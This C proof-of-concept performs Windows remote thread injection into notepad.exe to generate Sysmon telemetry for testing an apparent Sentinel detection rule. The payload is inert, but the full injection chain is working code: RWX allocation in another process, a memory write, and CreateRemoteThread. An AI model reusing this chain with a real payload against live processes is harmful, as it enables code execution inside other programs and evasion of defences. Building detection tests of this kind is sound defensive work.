/*
 * POC 1 - Remote Thread Injection (RWX) with inert payload (4 NOP + RET)
 *
 * Variant: T1055 / Remote Thread Injection (Win32, RWX-backed)
 * Target:  notepad.exe (must be running)
 * Build:   gcc poc1-nops.c -o poc1-nops.exe -ladvapi32
 *
 * Purpose:
 *   Exercise the canonical RTI call chain so that Sysmon emits the full
 *   telemetry sequence (EventID 1, 10, 8, 5) without executing anything
 *   malicious inside the victim process. The payload is 4 NOPs followed
 *   by a RET, so the remote thread returns immediately.
 *
 * Telemetry produced (with the Sysmon config in detection/sysmonconfig.xml):
 *   - EventID 1  ProcessCreate           (attacker)
 *   - EventID 10 ProcessAccess           (GrantedAccess = 0x102A)
 *   - EventID 8  CreateRemoteThread      (source -> target = notepad.exe)
 *   - EventID 5  ProcessTerminate        (attacker)
 */

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <wincrypt.h>

#define TARGET_PROCESS_NAME "notepad.exe"

static LARGE_INTEGER g_freq;
static LARGE_INTEGER g_t0;

static void ts_init(void) {
    QueryPerformanceFrequency(&g_freq);
    QueryPerformanceCounter(&g_t0);
}

static double ts_ms(void) {
    LARGE_INTEGER now;
    QueryPerformanceCounter(&now);
    return (double)(now.QuadPart - g_t0.QuadPart) * 1000.0 / (double)g_freq.QuadPart;
}

static void print_utc(void) {
    SYSTEMTIME st;
    GetSystemTime(&st);
    printf("[T] UTC %04u-%02u-%02u %02u:%02u:%02u.%03u | +%.2f ms\n",
           st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds,
           ts_ms());
}

static DWORD get_parent_pid(DWORD pid) {
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;

    if (Process32First(snap, &pe)) {
        do {
            if (pe.th32ProcessID == pid) {
                DWORD parent = pe.th32ParentProcessID;
                CloseHandle(snap);
                return parent;
            }
        } while (Process32Next(snap, &pe));
    }

    CloseHandle(snap);
    return 0;
}

static int sha256_file(const char *path, char *out_hex, size_t out_len) {
    HCRYPTPROV prov = 0;
    HCRYPTHASH hash = 0;
    HANDLE hf = INVALID_HANDLE_VALUE;
    BYTE buf[4096];
    BYTE digest[32];
    DWORD digest_len = 32;
    DWORD read = 0;
    int ok = 0;

    if (out_len < 65)
        return 0;

    hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE)
        return 0;

    if (!CryptAcquireContextA(&prov, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
        goto done;
    if (!CryptCreateHash(prov, CALG_SHA_256, 0, 0, &hash))
        goto done;

    while (ReadFile(hf, buf, sizeof(buf), &read, NULL) && read > 0) {
        if (!CryptHashData(hash, buf, read, 0))
            goto done;
    }

    if (!CryptGetHashParam(hash, HP_HASHVAL, digest, &digest_len, 0))
        goto done;

    for (DWORD i = 0; i < digest_len; i++)
        sprintf(out_hex + (i * 2), "%02X", digest[i]);
    out_hex[64] = '\0';
    ok = 1;

done:
    if (hash) CryptDestroyHash(hash);
    if (prov) CryptReleaseContext(prov, 0);
    if (hf != INVALID_HANDLE_VALUE) CloseHandle(hf);
    return ok;
}

static DWORD find_process(const char *name) {

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;

    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                DWORD pid = pe.th32ProcessID;
                CloseHandle(snap);
                return pid;
            }
        } while (Process32Next(snap, &pe));
    }

    CloseHandle(snap);
    return 0;
}

static void print_sentinel_check(DWORD attacker_pid, DWORD parent_pid, DWORD target_pid,
                                 DWORD thread_id, LPVOID start_addr, double duration_ms,
                                 const char *image_path, const char *sha256) {
    char host[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD host_len = sizeof(host);

    if (!GetComputerNameA(host, &host_len))
        strcpy(host, "(unknown)");

    printf("\n");
    printf("========== SENTINEL CHECK (compare with alert) ==========\n");
    printf("  agent_name                 = %s\n", host);
    printf("  alert_type                 = RTI_CHAIN_DETECTED\n");
    printf("  attack_mitre_id            = T1055\n");
    printf("  malicious_process_pid      = %lu\n", attacker_pid);
    printf("  parent_process_pid         = %lu\n", parent_pid);
    printf("  target_process_pid         = %lu\n", target_pid);
    printf("  malicious_process_image      = %s\n", image_path);
    printf("  target_process_image       = %s (open Notepad path in alert)\n", TARGET_PROCESS_NAME);
    printf("  malicious_process_sha256   = %s\n", sha256[0] ? sha256 : "(hash failed)");
    printf("  injection_access_rights    = 0x102a  (Sysmon E10, not requested mask)\n");
    printf("  injection_thread_id        = %lu\n", thread_id);
    printf("  injection_start_address    = %p\n", start_addr);
    printf("  attack_duration_ms         = ~%.2f  (expect similar in Sentinel)\n", duration_ms);
    printf("  guid                       = (attacker ProcessGuid -> E1/E10/E8 SourceProcessGuid)\n");
    printf("  target_process_guid        = (Notepad ProcessGuid -> E10 TargetProcessGuid)\n");
    printf("  Timeline_Create            = E1 ProcessCreate (attacker)\n");
    printf("  Timeline_Access            = E10 OpenProcess\n");
    printf("  Timeline_Thread            = E8 CreateRemoteThread (= TimeGenerated alert)\n");
    printf("  Timeline_Terminate         = E5 attacker exit\n");
    printf("=========================================================\n");
}

int main(void) {

    unsigned char payload[] = { 0x90, 0x90, 0x90, 0x90, 0xC3 };
    char image_path[MAX_PATH];
    char sha256[65] = { 0 };
    DWORD attacker_pid = GetCurrentProcessId();
    DWORD parent_pid = get_parent_pid(attacker_pid);
    DWORD target_pid;
    DWORD thread_id = 0;
    DWORD desiredAccess = PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD;
    HANDLE hProc;
    LPVOID remote;
    HANDLE hThread;

    ts_init();

    if (!GetModuleFileNameA(NULL, image_path, MAX_PATH))
        strcpy(image_path, "poc1-nops.exe");

    sha256_file(image_path, sha256, sizeof(sha256));

    printf("[POC] poc1-nops | RTI RWX | payload 4xNOP+RET\n");
    print_utc();
    printf("[+] Attacker PID %lu | Parent PID %lu\n", attacker_pid, parent_pid);
    printf("[+] Attacker image: %s\n", image_path);
    if (sha256[0])
        printf("[+] Attacker SHA256: %s\n", sha256);
    printf("[+] Host: ");
    {
        char host[MAX_COMPUTERNAME_LENGTH + 1];
        DWORD host_len = sizeof(host);
        if (GetComputerNameA(host, &host_len))
            printf("%s\n", host);
        else
            printf("(unknown)\n");
    }

    target_pid = find_process(TARGET_PROCESS_NAME);
    if (!target_pid) {
        printf("[-] Could not find %s\n", TARGET_PROCESS_NAME);
        return 1;
    }

    print_utc();
    printf("[+] Target %s PID %lu\n", TARGET_PROCESS_NAME, target_pid);

    print_utc();
    hProc = OpenProcess(desiredAccess, FALSE, target_pid);
    if (!hProc) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] OpenProcess OK | requested AccessMask = 0x%08lX | expect Sysmon E10 = 0x102a\n",
           desiredAccess);

    print_utc();
    remote = VirtualAllocEx(hProc, NULL, sizeof(payload), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote) {
        printf("[-] VirtualAllocEx failed: %lu\n", GetLastError());
        CloseHandle(hProc);
        return 1;
    }
    printf("[+] VirtualAllocEx RWX at %p\n", remote);

    print_utc();
    if (!WriteProcessMemory(hProc, remote, payload, sizeof(payload), NULL)) {
        printf("[-] WriteProcessMemory failed: %lu\n", GetLastError());
        CloseHandle(hProc);
        return 1;
    }
    printf("[+] WriteProcessMemory OK (%zu bytes)\n", sizeof(payload));

    print_utc();
    hThread = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
    if (!hThread) {
        printf("[-] CreateRemoteThread failed: %lu\n", GetLastError());
        CloseHandle(hProc);
        return 1;
    }
    thread_id = GetThreadId(hThread);
    printf("[+] CreateRemoteThread OK | ThreadId = %lu | StartAddress = %p\n", thread_id, remote);

    print_utc();
    printf("[+] Chain complete in %.2f ms (local timer, compare attack_duration_ms)\n", ts_ms());

    print_sentinel_check(attacker_pid, parent_pid, target_pid, thread_id, remote, ts_ms(),
                         image_path, sha256);

    CloseHandle(hThread);
    CloseHandle(hProc);
    return 0;
}
